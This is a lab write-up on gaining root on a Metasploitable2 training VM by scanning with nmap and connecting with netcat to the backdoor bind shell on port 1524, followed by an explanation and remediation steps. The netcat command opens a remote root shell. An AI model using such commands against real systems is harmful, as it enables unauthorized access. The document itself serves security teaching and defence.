# Lab 01: Enumeration & Port 1524 Bind Shell Exploitation (Metasploitable2)

* **Target IP:** `10.0.2.3` (Metasploitable2)
* **Attacker IP:** `10.0.2.x` (Kali Linux)
* **Vulnerability Type:** Unauthenticated Root Bind Shell Backdoor
* **Tools Used:** `nmap`, `nc` (Netcat)

---

## 1. Executive Summary

During routine network enumeration of the Metasploitable2 target (`10.0.2.3`), an open TCP port (`1524/tcp`) was identified running a root-level Bind Shell service (`ingreslock`). Using Netcat (`nc`), an unauthenticated connection was established directly to the target's `/bin/sh` interface, resulting in immediate `root` privilege compromise without requiring credentials or complex exploit payloads.

---

## 2. Reconnaissance & Enumeration

### Service & Version Detection
To identify open ports and underlying software versions on the target machine, a service version scan was executed using Nmap:

```bash
nmap -sV 10.0.2.3
```

### Key Findings
Among several exposed services, the following critical entry point was discovered:

```text
PORT     STATE SERVICE    VERSION
1524/tcp open  bindshell  Metasploitable root shell
```

*(Optional: Insert your terminal screenshot here using `![Nmap and Netcat Screenshot](../images/your-screenshot-name.png)`)*

---

## 3. Exploitation

Because the service on port `1524` is a raw TCP bind shell requiring no authentication handshake, Netcat (`nc`) was used to initiate a direct TCP connection:

```bash
nc 10.0.2.3 1524
```

### Post-Exploitation Verification
Upon establishing the connection, basic Linux enumeration commands were executed to verify the active session and privilege level:

```bash
whoami
# Output: root

hostname
# Output: metasploitable
```

---

## 4. Underlying Technical Mechanics (How It Works)

To understand why a single command resulted in full system compromise, the interaction can be broken down into three core mechanisms:

1. **Port Binding:** A background listener process on the target machine bound itself to `0.0.0.0:1524` (listening on all network interfaces) and piped its standard input/output streams (`stdin`/`stdout`) directly to the system shell (`/bin/sh`).
2. **TCP Socket Communication:** When `nc 10.0.2.3 1524` was executed from Kali, the two machines completed a standard **TCP Three-Way Handshake** (`SYN` -> `SYN-ACK` -> `ACK`). Any keystrokes sent from Kali are encapsulated in TCP packets, delivered to port `1524`, and executed locally by the target's shell.
3. **Linux Privilege Inheritance:** In Unix/Linux operating systems, child processes inherit the effective User ID (UID) and privileges of their parent process. Because the listener service on port `1524` was originally started by the `root` user (UID `0`), the spawned shell automatically granted full administrative privileges.

---

## 5. Defensive Remediation (How to Fix)

If this were a production server, the following steps should be taken immediately to remediate the vulnerability:

1. **Terminate & Disable the Backdoor Service:**
   Identify the process ID (PID) listening on port `1524` (e.g., via `ss -tulpn | grep 1524` or `netstat -antp`), terminate the process, and remove its startup entry from `/etc/inetd.conf` or system service managers.
2. **Enforce Host-Based Firewall Rules (Principle of Least Privilege):**
   Configure `iptables` or `ufw` to drop all unsolicited inbound traffic by default, explicitly allowing only essential business ports (e.g., `22/tcp` from trusted management IPs).
3. **Apply Principle of Least Privilege to Services:**
   Never run network-facing daemons as `root` unless strictly required; utilize dedicated, low-privileged service accounts instead.
